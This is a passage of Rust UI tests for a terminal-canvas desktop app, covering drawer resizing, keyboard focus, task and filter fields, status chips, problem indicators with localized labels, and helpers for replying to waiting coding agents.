        h.get_by_label("Réduire le panneau").click();
        steps(&mut h, 3);
        assert!((height(&h) - room * 0.45).abs() < 2.0);

        let edge = widget_rect(&h, EDGE_FR).center();
        drag(&mut h, edge, edge - Vec2::new(0.0, 60.0));
        assert!((height(&h) - room * 0.45 - 60.0).abs() < 8.0, "follows the pointer: {}", height(&h));
        for (to, expected) in [(5.0, room - 160.0), (890.0, 180.0)] {
            let edge = widget_rect(&h, EDGE_FR).center();
            drag(&mut h, edge, pos2(edge.x, to));
            assert!((height(&h) - expected).abs() < 1.0, "dragged to {to}: {}", height(&h));
        }
        let edge = widget_rect(&h, EDGE_FR).center();
        drag(&mut h, edge, pos2(edge.x, 856.0 - 300.0));
        h.state_mut().save_now();
    }
    let mut h = harness(&dir);
    steps(&mut h, 3);
    let kept = height(&h);
    assert!((kept - 300.0).abs() < 8.0, "kept after a restart: {kept}");
    // A short window gives way to the canvas without forgetting the height; a shorter one is shared.
    h.set_size(Vec2::new(1400.0, 480.0));
    steps(&mut h, 3);
    assert_eq!(h.state().room().height(), 160.0);
    h.get_by_label("Agrandir le panneau").click();
    steps(&mut h, 3);
    assert_eq!(h.state().room().height(), 160.0, "enlarged too");
    h.set_size(Vec2::new(1400.0, 400.0));
    steps(&mut h, 3);
    assert_eq!(h.state().room().height(), (400.0 - 96.0) / 2.0);
    h.set_size(Vec2::new(1400.0, 900.0));
    steps(&mut h, 3);
    h.get_by_label("Réduire le panneau").click();
    steps(&mut h, 3);
    assert_eq!(height(&h), kept);
    // Long after that click: not the third of a triple one.
    steps(&mut h, 45);
    let edge = widget_rect(&h, EDGE_FR).center();
    double_click_at(&mut h, edge);
    assert!((height(&h) - room * 0.45).abs() < 2.0, "a double-click: the default height");
}

#[test]
fn ctrl_shift_t_opens_tasks_and_focuses_the_quick_add() {
    use tcanvas::features::drawer::Tab;
    let dir = temp_dir("drawer-ctrl-t");
    let mut h = harness(&dir);
    let card = drawer_scene(&mut h);
    h.state_mut().dispatch(vec![Event::FocusCard(card.clone()), Event::ToggleChanges]);
    steps(&mut h, 3);
    ctrl_shift(&h, Key::T);
    steps(&mut h, 3);
    assert_eq!(drawer_tab(&h), Some(Tab::Tasks), "in place of the changes");
    type_text(&mut h, "Dark mode");
    assert_eq!(h.state().tasks.quick_text(), "Dark mode");
    assert!(h.state().cards.written(&card).is_empty(), "{:?}", h.state().cards.written(&card));
    // Closed by the same shortcut: the terminal has the keyboard again, the text waits.
    ctrl_shift(&h, Key::T);
    steps(&mut h, 3);
    assert_eq!(drawer_tab(&h), None);
    type_text(&mut h, "ls");
    assert_eq!(String::from_utf8_lossy(&h.state().cards.written(&card)), "ls");
    assert_eq!(h.state().tasks.quick_text(), "Dark mode");
}

#[test]
fn escape_in_the_quick_add_gives_the_keyboard_back_and_never_reaches_the_terminal() {
    let dir = temp_dir("drawer-escape");
    let mut h = harness(&dir);
    let card = drawer_scene(&mut h);
    h.state_mut().dispatch(vec![Event::FocusCard(card.clone())]);
    ctrl_shift(&h, Key::T);
    steps(&mut h, 3);
    type_text(&mut h, "Dark mode");
    h.key_press(Key::Escape);
    steps(&mut h, 3);
    assert!(h.state().cards.written(&card).is_empty(), "Escape would interrupt what runs there");
    assert_eq!(h.state().world.focused.as_deref(), Some(card.as_str()));
    type_text(&mut h, "ls");
    assert_eq!(String::from_utf8_lossy(&h.state().cards.written(&card)), "ls");
}

/// Typed text stays, whatever the drawer does.
#[test]
fn text_typed_in_the_drawer_survives_its_tabs_its_size_and_the_open_project() {
    let dir = temp_dir("drawer-text");
    let mut h = harness(&dir);
    drawer_scene(&mut h);
    add_project(&mut h, "web", Rect::from_min_size(pos2(9000.0, 0.0), Vec2::new(800.0, 500.0)));
    ctrl_shift(&h, Key::T);
    steps(&mut h, 3);
    type_text(&mut h, "Dark mode");
    for label in ["Agrandir le panneau", "Changements 2", "Tâches 4", "Réduire le panneau", "Fermer le panneau", "Tâches 4"] {
        h.get_by_label(label).click();
        steps(&mut h, 3);
        assert_eq!(h.state().tasks.quick_text(), "Dark mode", "{label}");
    }
    // The task editor, over the drawer.
    h.get_by_label("Invoice PDF").click();
    steps(&mut h, 3);
    let title = h.get_all_by_role(egui::accesskit::Role::TextInput).find(|n| n.value().as_deref() == Some("Invoice PDF")).expect("the title's field");
    title.focus();
    title.type_text(" v2");
    steps(&mut h, 2);
    for ev in [Event::ToggleChanges, Event::ToggleChanges, Event::EnterSpace("p-web".into()), Event::EnterSpace("p-shop".into()), Event::ShowChanges] {
        h.state_mut().dispatch(vec![ev.clone()]);
        steps(&mut h, 3);
        assert_eq!(h.state().tasks.editor().map(|e| e.title.as_str()), Some("Invoice PDF v2"), "{ev:?}");
    }
    assert_eq!(h.state().tasks.quick_text(), "Dark mode");
}

#[test]
fn showing_a_task_borrows_the_keyboard_until_the_drawer_closes() {
    use tcanvas::features::drawer::Tab;
    let dir = temp_dir("drawer-show-task");
    let mut h = harness(&dir);
    let card = drawer_scene(&mut h);
    h.state_mut().dispatch(vec![Event::FocusCard(card.clone()), Event::ShowChanges]);
    steps(&mut h, 3);
    h.state_mut().dispatch(vec![Event::ShowTask { project: "p-shop".into(), task: "pdf".into() }]);
    steps(&mut h, 3);
    assert_eq!(drawer_tab(&h), Some(Tab::Tasks), "the right tab, even with the other one open");
    assert_eq!(h.state().world.focused, None);
    h.get_by_label("Fermer le panneau").click();
    steps(&mut h, 3);
    assert_eq!(h.state().world.focused.as_deref(), Some(card.as_str()), "given back");
    // Left for good meanwhile (a click on the empty canvas): not given back.
    h.state_mut().dispatch(vec![Event::ShowTask { project: "p-shop".into(), task: "pdf".into() }]);
    steps(&mut h, 3);
    h.state_mut().dispatch(vec![Event::Unfocus]);
    h.get_by_label("Fermer le panneau").click();
    steps(&mut h, 3);
    assert_eq!(h.state().world.focused, None);
}

#[test]
fn one_click_on_a_chip_filters_even_while_counts_change() {
    let dir = temp_dir("chips-click");
    let mut h = harness(&dir);
    let stuck = add_card(&mut h, "stuck", pos2(6000.0, 4000.0));
    let busy = add_card(&mut h, "busy", pos2(0.0, 0.0));
    set_status(&mut h, &stuck, TermStatus::WaitingInput);
    set_status(&mut h, &busy, TermStatus::Running);
    steps(&mut h, 3);
    assert!(h.query_by_label("1 actif").is_some() && h.query_by_label_contains("0 ").is_none(), "no chip at zero");
    let before = widget_rect(&h, "1 en attente");
    // Every frame of the click, another status comes and goes, and tmux goes missing.
    let flip = |h: &mut Harness<'_, App>, k: usize| {
        set_status(h, &busy, [TermStatus::Idle, TermStatus::Exited(1), TermStatus::Idle][k]);
        h.state_mut().dispatch(vec![Event::Agent(AgentEvent::Error { problem: protocol::Problem::TmuxMissing { detail: "x".into() } })]);
        assert_eq!(widget_rect(h, if k == 0 { "1 en attente" } else { "0 actif" }).min.y, before.min.y);
    };
    click_label_while(&mut h, "1 en attente", flip);
    h.step();
    assert_eq!(widget_rect(&h, "1 en attente"), before, "still under the pointer, now that it is on");
    assert!(h.query_by_label("0 actif").is_some() && h.query_by_label("1 inactif").is_none() && h.query_by_label("tmux absent").is_none());
    assert!(h.query_by_label("Effacer le filtre (1/2)").is_some(), "one click was enough");
    // The pointer leaves: the chips follow the statuses again.
    h.event(egui::Event::PointerMoved(pos2(700.0, 400.0)));
    steps(&mut h, 45);
    assert!(h.query_by_label("0 actif").is_none() && h.query_by_label("1 inactif").is_some() && h.query_by_label("tmux absent").is_some());
    screen_of(&h, &stuck);
}

#[test]
fn ctrl_shift_f_opens_the_filter_field_and_escape_gives_the_keyboard_back() {
    use egui::accesskit::Role;
    let dir = temp_dir("filter-field");
    let mut h = harness(&dir);
    let card = drawer_scene(&mut h);
    h.state_mut().dispatch(vec![Event::FocusCard(card.clone())]);
    steps(&mut h, 2);
    let fields = |h: &Harness<'_, App>| h.query_all_by_role(Role::TextInput).count();
    assert_eq!(fields(&h), 0, "a magnifier");
    ctrl_shift(&h, Key::F);
    steps(&mut h, 2);
    assert_eq!(fields(&h), 1);
    assert!(h.query_by_label("Filtrer les terminaux").is_none());
    h.key_press(Key::Escape);
    steps(&mut h, 3);
    assert_eq!(fields(&h), 0, "empty: a magnifier again");
    assert_eq!(h.state().world.focused.as_deref(), Some(card.as_str()));
    // With some text it stays, and the filter with it.
    h.get_by_label("Filtrer les terminaux").click();
    steps(&mut h, 3);
    type_text(&mut h, "serv");
    h.key_press(Key::Escape);
    steps(&mut h, 3);
    assert_eq!((fields(&h), h.state().filters.text.as_str()), (1, "serv"));
    type_text(&mut h, "ls");
    assert_eq!(String::from_utf8_lossy(&h.state().cards.written(&card)), "ls", "nothing but what was typed after Escape");
    h.get_by_label("Effacer le filtre (1/1)").click();
    steps(&mut h, 3);
    assert_eq!(fields(&h), 0);
}

#[test]
fn closing_the_drawer_while_filtering_leaves_the_keyboard_to_the_filter() {
    let dir = temp_dir("filter-drawer-close");
    let mut h = harness(&dir);
    let card = drawer_scene(&mut h);
    h.state_mut().dispatch(vec![Event::FocusCard(card.clone()), Event::ToggleTasks]);
    steps(&mut h, 3);
    ctrl_shift(&h, Key::F);
    steps(&mut h, 3);
    type_text(&mut h, "se");
    ctrl_shift(&h, Key::T);
    steps(&mut h, 3);
    type_text(&mut h, "rv");
    assert_eq!((h.state().filters.text.as_str(), h.state().world.focused.as_deref()), ("serv", None));
    h.key_press(Key::Escape);
    steps(&mut h, 3);
    assert!(h.state().cards.written(&card).is_empty(), "Escape leaves the filter, it interrupts nothing");
    assert_eq!(h.state().world.focused.as_deref(), Some(card.as_str()));
}

#[test]
fn escape_gives_the_keyboard_back_after_a_click_in_the_drawer() {
    let dir = temp_dir("drawer-click-escape");
    let mut h = harness(&dir);
    let card = drawer_scene(&mut h);
    h.state_mut().dispatch(vec![Event::FocusCard(card.clone())]);
    steps(&mut h, 2);
    ctrl_shift(&h, Key::T);
    steps(&mut h, 3);
    type_text(&mut h, "abc");
    h.get_by_label("Agrandir le panneau").click();
    steps(&mut h, 3);
    assert_eq!(h.state().world.focused, None);
    h.key_press(Key::Escape);
    steps(&mut h, 3);
    assert_eq!(h.state().world.focused.as_deref(), Some(card.as_str()));
    type_text(&mut h, "ls");
    assert_eq!(h.state().cards.written(&card), b"ls", "not the Escape");
    assert_eq!(h.state().tasks.quick_text(), "abc", "and nothing typed is lost");
}

#[test]
fn a_pointer_left_on_the_chips_does_not_hide_problems_for_long() {
    let dir = temp_dir("chips-rest");
    let mut h = harness(&dir);
    let card = drawer_scene(&mut h);
    set_status(&mut h, &card, TermStatus::Running);
    steps(&mut h, 3);
    h.event(egui::Event::PointerMoved(widget_rect(&h, "1 actif").center()));
    steps(&mut h, 3);
    h.state_mut().agent_failed("no WSL");
    set_status(&mut h, &card, TermStatus::WaitingInput);
    steps(&mut h, 3);
    assert!(h.query_by_label("agent absent").is_none(), "someone may be about to click");
    for _ in 0..300 {
        h.step();
        if h.query_by_label("agent absent").is_some() {
            break;
        }
    }
    assert!(h.query_by_label("agent absent").is_some() && h.query_by_label("1 en attente").is_some() && h.query_by_label("0 actif").is_none());
}

#[test]
fn undo_and_errors_stay_in_view_when_the_tasks_are_scrolled() {
    let dir = temp_dir("tasks-outcome");
    let mut h = harness(&dir);
    drawer_scene(&mut h);
    let model = shop_tasks()[0].clone();
    let tasks = (0..40)
        .map(|i| protocol::Task { id: format!("id{i}"), reference: format!("r{i}"), title: format!("Task number {i}"), status: protocol::TaskStatus::Todo, depends_on: vec![], ..model.clone() })
        .collect();
    h.state_mut().dispatch(vec![task_board("p-shop", tasks), Event::ToggleTasks]);
    steps(&mut h, 4);
    let at = widget_rect(&h, "Task number 3").center();
    wheel_at(&mut h, at, -600.0);
    steps(&mut h, 30);
    let top = h.state().room().max.y;
    let in_view = |h: &Harness<'_, App>, label: &str| h.query_by_label(label).is_some_and(|n| n.rect().min.y > top && n.rect().max.y < h.ctx.content_rect().max.y - 40.0);
    let seen: Vec<String> = (4..40)
        .map(|i| format!("Task number {i}"))
        .filter(|l| h.query_all_by_label(l).next().is_some_and(|n| n.rect().min.y > top + 60.0 && n.rect().max.y < h.ctx.content_rect().max.y - 60.0))
        .collect();
    h.event(egui::Event::PointerGone);
    steps(&mut h, 5);
    task_menu(&mut h, &seen[2]);
    h.get_by_label("Supprimer").click();
    steps(&mut h, 3);
    let (id, ..) = last_edit(&h);
    edited(&mut h, id, None);
    steps(&mut h, 3);
    assert!(in_view(&h, "Rétablir"));
    h.event(egui::Event::PointerGone);
    steps(&mut h, 5);
    task_menu(&mut h, &seen[1]);
    h.get_by_label("Monter").click();
    steps(&mut h, 3);
    let (id, ..) = last_edit(&h);
    edited(&mut h, id, Some(protocol::Problem::TasksFailed { detail: "disk full".into() }));
    steps(&mut h, 3);
    assert!(in_view(&h, "Liste de tâches non enregistrée : disk full") && in_view(&h, "Rétablir"));
}

#[test]
fn typing_a_filter_never_reaches_a_terminal() {
    let dir = temp_dir("filter-typing");
    let mut h = harness(&dir);
    let card = drawer_scene(&mut h);
    h.state_mut().dispatch(vec![Event::FocusCard(card.clone())]);
    steps(&mut h, 2);
    ctrl_shift(&h, Key::F);
    h.step();
    for text in ["s", "e", "r"] {
        h.event(egui::Event::Text(text.into()));
        h.step();
    }
    h.key_press(Key::Enter);
    steps(&mut h, 3);
    // After Enter the matches are looked at: nothing has the keyboard.
    type_text(&mut h, "rm");
    assert_eq!(h.state().filters.text, "ser");
    assert!(h.state().cards.written(&card).is_empty(), "{:?}", h.state().cards.written(&card));
}

#[test]
fn hooks_and_agent_problems_show_with_their_button() {
    let dir = temp_dir("problems");
    let mut h = harness(&dir);
    drawer_scene(&mut h);
    for label in ["hooks", "agent absent", "tmux absent", "Installer", "Réessayer"] {
        assert!(h.query_by_label(label).is_none(), "{label}: all is well");
    }
    let hooks = |hooks| Event::Agent(AgentEvent::HooksChanged { hooks, hooks_outdated: false });
    h.state_mut().dispatch(vec![hooks(protocol::Hooks::Missing)]);
    steps(&mut h, 2);
    assert!(h.query_by_label("hooks").is_some());
    h.get_by_label("Installer").click();
    steps(&mut h, 2);
    assert!(h.state().agent_sent().contains(&protocol::AgentCmd::InstallHooks));
    h.state_mut().dispatch(vec![hooks(protocol::Hooks::Installed)]);
    steps(&mut h, 2);
    assert!(h.query_by_label("hooks").is_none());

    h.state_mut().agent_failed("no WSL");
    steps(&mut h, 2);
    assert!(h.query_by_label("agent absent").is_some());
    h.get_by_label("Réessayer").click();
    steps(&mut h, 2);
    assert!(h.query_by_label("agent absent").is_none(), "started again");
}

/// Every problem at once, a tab open, a filter typed, terminals in every status: whatever the width,
/// the problems and their button are within reach, and nothing overlaps.
#[test]
fn problems_stay_within_reach_in_a_narrow_window() {
    use egui::accesskit::Role;
    use egui_kittest::kittest::NodeT as _;
    for (width, agent_missing) in [(640.0, false), (640.0, true), (1000.0, false), (1000.0, true), (1400.0, false), (2400.0, true)] {
        let dir = temp_dir(&format!("problems-{width}-{agent_missing}"));
        let mut h = harness(&dir);
        drawer_scene(&mut h);
        for (k, status) in [TermStatus::WaitingInput, TermStatus::Running, TermStatus::Idle, TermStatus::Exited(1), TermStatus::Dead].into_iter().enumerate() {
            let id = add_card(&mut h, &format!("t{k}"), pos2(700.0 * (k + 1) as f32, 40.0));
            set_status(&mut h, &id, status);
        }
        h.set_size(Vec2::new(width, 700.0));
        // The layout cannot be written.
        std::fs::create_dir_all(dir.join("layout.json.tmp")).unwrap();
        h.state_mut().save_now();
        let tmux = Event::Agent(AgentEvent::Error { problem: protocol::Problem::TmuxMissing { detail: "not found".into() } });
        h.state_mut().dispatch(vec![tmux, Event::Agent(AgentEvent::HooksChanged { hooks: protocol::Hooks::Missing, hooks_outdated: false }), Event::ShowChanges]);
        if agent_missing {
            h.state_mut().agent_failed("no WSL");
        }
        ctrl_shift(&h, Key::F);
        steps(&mut h, 2);
        type_text(&mut h, "shop");
        let bar = Rect::from_min_max(pos2(h.state().room().min.x, 700.0 - 44.0), pos2(width, 700.0));
        let mut parts: Vec<(String, Rect)> = h
            .query_all_by_role(Role::Button)
            .filter(|n| bar.contains(n.rect().center()))
            .map(|n| (n.accesskit_node().label().map(|l| l.to_string()).unwrap_or_default(), n.rect()))
            // Scrolled out of their part of the bar when narrow.
            .filter(|(name, _)| !name.starts_with(|c: char| c.is_ascii_digit()) || name.ends_with("problèmes"))
            .collect();
        parts.sort_by(|a, b| a.1.min.x.total_cmp(&b.1.min.x));
        for (name, rect) in &parts {
            assert!(bar.contains_rect(*rect), "{width}: {name} out of the bar: {rect:?}");
        }
        for pair in parts.windows(2) {
            assert!(pair[0].1.max.x <= pair[1].1.min.x, "{width}: {} over {}", pair[0].0, pair[1].0);
        }
        // The settings' gear never scrolls away.
        for name in ["Changements 2", "Tâches 4", "Agrandir le panneau", "Fermer le panneau", "Effacer le filtre (6/6)", "Réglages"] {
            assert!(parts.iter().any(|(n, _)| n == name), "{width}: {name} missing: {parts:?}");
        }
        assert_eq!(parts.last().map(|(n, _)| n.as_str()), Some("Réglages"), "{width}: the gear at the right end");
        if h.query_by_label("3 problèmes").is_some() {
            assert!(width < 2000.0);
            h.get_by_label("3 problèmes").click();
            steps(&mut h, 3);
        }
        let screen = Rect::from_min_size(Pos2::ZERO, Vec2::new(width, 700.0));
        let (what, button) = if agent_missing { ("agent absent", "Réessayer") } else { ("hooks", "Installer") };
        for label in ["tmux absent", "disposition non enregistrée", what, button] {
            assert!(screen.contains_rect(widget_rect(&h, label)), "{width}: {label} out of sight");
        }
        let sent = h.state().agent_sent().len();
        h.get_by_label(button).click();
        steps(&mut h, 3);
        if agent_missing {
            assert!(h.query_by_label("agent absent").is_none(), "{width}: started again");
        } else {
            assert_eq!(h.state().agent_sent()[sent..], [protocol::AgentCmd::InstallHooks], "{width}");
        }
    }
}

#[test]
fn the_status_chips_scroll_when_the_bar_is_too_narrow() {
    let dir = temp_dir("bar-narrow");
    let mut h = harness(&dir);
    drawer_scene(&mut h);
    for (k, status) in [TermStatus::WaitingInput, TermStatus::Running, TermStatus::Idle, TermStatus::Exited(1), TermStatus::Dead].into_iter().enumerate() {
        let id = add_card(&mut h, &format!("t{k}"), pos2(700.0 * (k + 1) as f32, 40.0));
        set_status(&mut h, &id, status);
    }
    h.set_size(Vec2::new(640.0, 700.0));
    steps(&mut h, 3);
    // The settings' gear stays on their right.
    let gear = widget_rect(&h, "Réglages");
    let inside = |h: &Harness<'_, App>| widget_rect(h, "1 arrêté").max.x <= widget_rect(h, "Réglages").min.x;
    assert!(!inside(&h), "the last chip is further right");
    let over = widget_rect(&h, "1 en attente").center();
    let cam = screens(&h);
    wheel_at(&mut h, over, -3000.0);
    assert!(inside(&h), "the wheel brings it");
    assert_eq!((screens(&h), widget_rect(&h, "Réglages")), (cam, gear));
    // The rail expanded in that window leaves even less room: the wheel still brings the last chip,
    // and the gear stays.
    h.get_by_label("Déplier la colonne").click();
    h.state_mut().dispatch(vec![Event::ShowChanges]);
    steps(&mut h, 4);
    let bar = Rect::from_min_max(pos2(288.0, 656.0), pos2(640.0, 700.0));
    assert!(bar.contains_rect(widget_rect(&h, "Changements 2")));
    // Between the filter's button and the gear: the chips, in less room.
    let over = pos2((widget_rect(&h, "Filtrer les terminaux").max.x + widget_rect(&h, "Réglages").min.x) / 2.0, bar.center().y);
    wheel_at(&mut h, over, -3000.0);
    assert!(bar.contains_rect(widget_rect(&h, "1 arrêté")), "{:?}", widget_rect(&h, "1 arrêté"));
    assert!(bar.contains_rect(widget_rect(&h, "Réglages")), "the gear never scrolls away");
}

#[test]
fn the_drawer_takes_its_room_from_the_tiles_and_gives_it_back() {
    let dir = temp_dir("drawer-framed");
    let mut h = harness(&dir);
    drawer_scene(&mut h);
    // Every tile reaches the bottom of the room, whatever the drawer leaves of it.
    let fills = |h: &Harness<'_, App>| {
        let room = h.state().room();
        let bottom = h.state().world.members("p-shop").filter_map(|c| c.screen).map(|r| r.max.y).fold(0.0, f32::max);
        shows_project(h, "p-shop") && (room.max.y - bottom - 8.0).abs() < 1.0
    };
    assert!(fills(&h));
    let full = h.state().room();
    for label in ["Changements 2", "Agrandir le panneau", "Tâches 4", "Fermer le panneau"] {
        h.get_by_label(label).click();
        steps(&mut h, 3);
        assert!(fills(&h), "{label}: in {:?}", h.state().room());
    }
    assert_eq!(h.state().room(), full, "back as it was");
    h.get_by_label("Changements 2").click();
    steps(&mut h, 3);
    let edge = widget_rect(&h, EDGE_FR).center();
    drag(&mut h, edge, edge - Vec2::new(0.0, 80.0));
    assert!(fills(&h), "resized by hand");
}

#[test]
fn scrolling_the_drawer_never_moves_the_canvas() {
    let dir = temp_dir("drawer-scroll");
    let mut h = harness(&dir);
    drawer_scene(&mut h);
    let diff: String = (0..300).map(|i| format!("+line {i}\n")).collect();
    h.state_mut().dispatch(vec![Event::ShowChanges]);
    steps(&mut h, 3);
    h.state_mut().dispatch(vec![Event::Agent(AgentEvent::Diff { key: "p-shop".into(), file: "src/main.rs".into(), text: diff_of("src/main.rs", &diff), truncated: false, problem: None })]);
    steps(&mut h, 3);
    let cam = screens(&h);
    let over_diff = h.get_by_label("+line 3").rect().left_center() + Vec2::new(5.0, 0.0);
    let over_list = widget_rect(&h, "Fichier modifié src/main.rs").center();
    let over_bar = pos2(900.0, 878.0);
    for p in [over_diff, over_list, over_bar] {
        wheel_at(&mut h, p, -300.0);
        assert_eq!(screens(&h), cam, "wheel at {p:?}");
        drag(&mut h, p, p - Vec2::new(0.0, 40.0));
        assert_eq!(screens(&h), cam, "drag at {p:?}");
    }
    assert!(h.query_by_label("+line 3").is_none(), "the diff scrolled");
    h.state_mut().dispatch(vec![Event::ToggleTasks]);
    steps(&mut h, 3);
    let p = widget_rect(&h, "Invoice PDF").center();
    wheel_at(&mut h, p, -300.0);
    assert_eq!(screens(&h), cam);
}

#[test]
fn a_merge_message_being_typed_survives_the_drawer() {
    use egui::accesskit::Role;
    let dir = temp_dir("drawer-merge-text");
    let mut h = harness(&dir);
    merge_review(&mut h, review_summary(protocol::ReviewState::Ahead));
    add_project(&mut h, "web", Rect::from_min_size(pos2(9000.0, 0.0), Vec2::new(800.0, 500.0)));
    assert!(click_merge(&mut h, "Fusionner…"));
    steps(&mut h, 30);
    h.get_by_label("Squash en un seul commit").click();
    steps(&mut h, 4);
    let message = h.get_all_by_role(Role::MultilineTextInput).next().expect("the message");
    message.focus();
    message.type_text(" (v2)");
    steps(&mut h, 2);
    for ev in [Event::ToggleTasks, Event::ToggleTasks, Event::SetDrawerHeight(Some(500.0)), Event::EnterSpace("p-web".into()), Event::EnterSpace("p-shop".into()), Event::ShowChanges] {
        h.state_mut().dispatch(vec![ev.clone()]);
        steps(&mut h, 3);
        let typed = h.query_all_by_role(Role::MultilineTextInput).next().and_then(|n| n.value()).unwrap_or_default();
        assert!(typed.contains("(v2)"), "{ev:?}: {typed:?}");
    }
}

/// The header names the group's own folder: the list says when it shows another one.
#[test]
fn a_worktree_shown_in_the_drawer_is_named_there() {
    let dir = temp_dir("drawer-worktree");
    let mut h = harness(&dir);
    shop_group(&mut h);
    h.state_mut().dispatch(vec![shop_worktrees("p-shop"), worktree_changes("p-shop", "/home/me/shop", "main", "own.rs"), Event::ShowChanges]);
    steps(&mut h, 3);
    let in_list = |h: &Harness<'_, App>, label: &str| h.query_all_by_label(label).any(|n| n.rect().min.y > h.state().room().max.y);
    assert!(in_list(&h, "Fichier modifié own.rs") && !in_list(&h, "/home/me/shop") && !in_list(&h, "main"));
    h.state_mut().dispatch(vec![Event::ViewWorktree("p-shop".into(), Some(INVOICES.into()))]);
    steps(&mut h, 3);
    assert!(in_list(&h, INVOICES), "named before its changes arrive");
    let key = tcanvas::features::changes::view_key("p-shop", INVOICES);
    h.state_mut().dispatch(vec![worktree_changes(&key, INVOICES, "feat/invoices", "pdf.rs")]);
    steps(&mut h, 3);
    assert!(in_list(&h, "Fichier modifié pdf.rs") && in_list(&h, INVOICES) && in_list(&h, "feat/invoices"));
}

#[test]
fn a_project_without_a_folder_says_why_it_has_no_changes() {
    for (lang, text) in [
        (Lang::Fr, "Ce projet n'est relié à aucun dossier : il n'a pas de changements à montrer. Reliez-le à son dossier depuis l'en-tête."),
        (Lang::En, "This project is not linked to a folder, so it has no changes to show. Link it to its folder from the header."),
    ] {
        let dir = temp_dir(&format!("changes-unlinked-{lang:?}"));
        let mut h = harness_in(&dir, lang);
        let id = add_project(&mut h, "draft", Rect::from_min_size(Pos2::ZERO, Vec2::new(1400.0, 500.0)));
        h.state_mut().dispatch(vec![Event::EnterSpace(id), Event::ToggleChanges]);
        steps(&mut h, 3);
        assert!(h.query_by_label(text).is_some());
    }
}

#[test]
fn the_status_bar_and_the_drawer_in_english() {
    let dir = temp_dir("drawer-english");
    let mut h = harness_in(&dir, Lang::En);
    let card = drawer_scene(&mut h);
    set_status(&mut h, &card, TermStatus::WaitingInput);
    h.state_mut().agent_failed("no WSL");
    steps(&mut h, 3);
    for label in ["Changes 2", "Tasks 4", "Filter the terminals", "1 waiting", "agent missing", "Retry"] {
        assert!(h.query_by_label(label).is_some(), "{label} missing");
    }
    h.get_by_label("Changes 2").click();
    steps(&mut h, 3);
    for label in [
        "Enlarge the panel",
        "Close the panel",
        "Drag to resize the panel · double-click: default size",
        "Working changes",
        "Review branch",
        "Uncommitted 2",
        "Unified",
        "Side by side",
        "Wrap",
        "Follow",
    ] {
        assert!(h.query_by_label(label).is_some(), "{label} missing");
    }
    h.get_by_label("1 waiting").click();
    steps(&mut h, 3);
    assert!(h.query_by_label("Clear filter (1/1)").is_some());
}

// --- Replies from "Your turn" ----------------------------------------------------------------

use protocol::{Problem, WaitingFor};

/// A coding agent's state in a card: what it waits for (`Some`), or at work (`None`).
fn agent_state(h: &mut Harness<'_, App>, id: &str, waiting_for: Option<WaitingFor>) {
    agent_info(h, id, |i| {
        (i.status, i.waiting_for) = (if waiting_for.is_some() { TermStatus::WaitingInput } else { TermStatus::Running }, waiting_for);
        i.message_to = (waiting_for == Some(WaitingFor::Message)).then(|| "10 11 s".into());
    });
}

fn agent_info(h: &mut Harness<'_, App>, id: &str, change: impl FnOnce(&mut SessionInfo)) {
    let mut info = h.state().world.card(id).unwrap().info.clone().expect("a status first");
    change(&mut info);
    h.state_mut().dispatch(vec![Event::Agent(AgentEvent::Session(info))]);
}

/// The agent asks for a permission: no message is expected any more.
fn asks(h: &mut Harness<'_, App>, id: &str) {
    agent_state(h, id, Some(WaitingFor::Choice));
}

/// `shop` open, its `shell` terminal with the keyboard; a Claude Code named `writer` in `blog`, and
/// another one in `shop`, both expecting a message. Returns `shell`, the `writer` of `blog` and the
/// one of `shop`.
fn reply_scene(h: &mut Harness<'_, App>) -> (String, String, String) {
    let shop = add_project(h, "shop", Rect::from_min_size(Pos2::ZERO, Vec2::new(1400.0, 500.0)));
    add_project(h, "blog", Rect::from_min_size(pos2(0.0, 4000.0), Vec2::new(1400.0, 500.0)));
    let shell = add_card(h, "shell", pos2(40.0, 40.0));
    let blog = add_card(h, "writer", pos2(40.0, 4040.0));
    let near = add_card(h, "writer", pos2(700.0, 40.0));
    agent_hello(h);
    h.state_mut().dispatch(vec![Event::EnterSpace(shop), Event::FocusCard(shell.clone())]);
    set_status(h, &shell, TermStatus::Idle);
    for id in [&blog, &near] {
        set_status(h, id, TermStatus::Running);
        agent_info(h, id, |i| (i.command, i.last_prompt, i.agent_prompt_mark) = (Some("claude".into()), Some("which icon set?".into()), Some("m1".into())));
        agent_state(h, id, Some(WaitingFor::Message));
    }
    steps(h, 3);
    (shell, blog, near)
}

fn reply_button(project: &str) -> String {
    (i18n::t().queue_reply_a11y)("writer", project)
}

fn open_reply(h: &mut Harness<'_, App>, project: &str) {
    h.get_by_label(&reply_button(project)).click();
    steps(h, 3);
}

/// The text of the open reply field, if one is open.
fn reply_field(h: &Harness<'_, App>) -> Option<String> {
    h.query_by_role(egui::accesskit::Role::MultilineTextInput).map(|n| n.value().unwrap_or_default())
}

/// What is typed on the very next frame, then a while later.
fn type_on(h: &mut Harness<'_, App>) {
    for _ in 0..4 {
        h.event(egui::Event::Text("x".into()));
        h.key_press(Key::Enter);
        h.step();
    }
    steps(h, 40);
    h.event(egui::Event::Text("y".into()));
    h.key_press(Key::Enter);
    steps(h, 2);
}

fn enter(pressed: bool) -> egui::Event {
    egui::Event::Key { key: Key::Enter, physical_key: None, pressed, repeat: false, modifiers: Modifiers::NONE }
}

/// Input that comes within one frame (the harness gives each event its own).
fn one_frame(h: &mut Harness<'_, App>, events: Vec<egui::Event>) {
    h.input_mut().events.extend(events);
    h.step();
}

fn nothing_typed(h: &Harness<'_, App>, what: &str) {
    for card in &h.state().world.cards {
        assert_eq!(String::from_utf8_lossy(&h.state().cards.written(&card.id)), "", "{what}: {}", card.title());
    }
}

fn session(id: &str) -> String {
    format!("tc_{id}")
}

/// Every reply asked of the agent: (session, text). Each one only for an agent that expects it.
fn replies_sent(h: &Harness<'_, App>) -> Vec<(String, String)> {
    let sent = h.state().agent_sent().iter().filter_map(|c| match c {
        protocol::AgentCmd::SendText { session, text, enter, only_if_ready, .. } => {
            assert!(*enter && *only_if_ready, "{c:?}");
            Some((session.clone(), text.clone()))
        }
        _ => None,
    });
    sent.collect()
}

fn answer(h: &mut Harness<'_, App>, request: u64, problem: Option<Problem>, pasted: bool) {
    h.state_mut().dispatch(vec![Event::Agent(AgentEvent::TextSent { id: request, session: String::new(), problem, pasted })]);
    steps(h, 3);
}

fn draft(h: &Harness<'_, App>, id: &str) -> Option<String> {
    h.state().queue.replies.draft(id).map(String::from)
}

#[test]
fn a_ready_row_offers_a_reply() {
    let dir = temp_dir("reply-offer");
    let mut h = harness(&dir);
    let (_, blog, _) = reply_scene(&mut h);
    open_reply(&mut h, "blog");
    assert_eq!(reply_field(&h).as_deref(), Some(""));
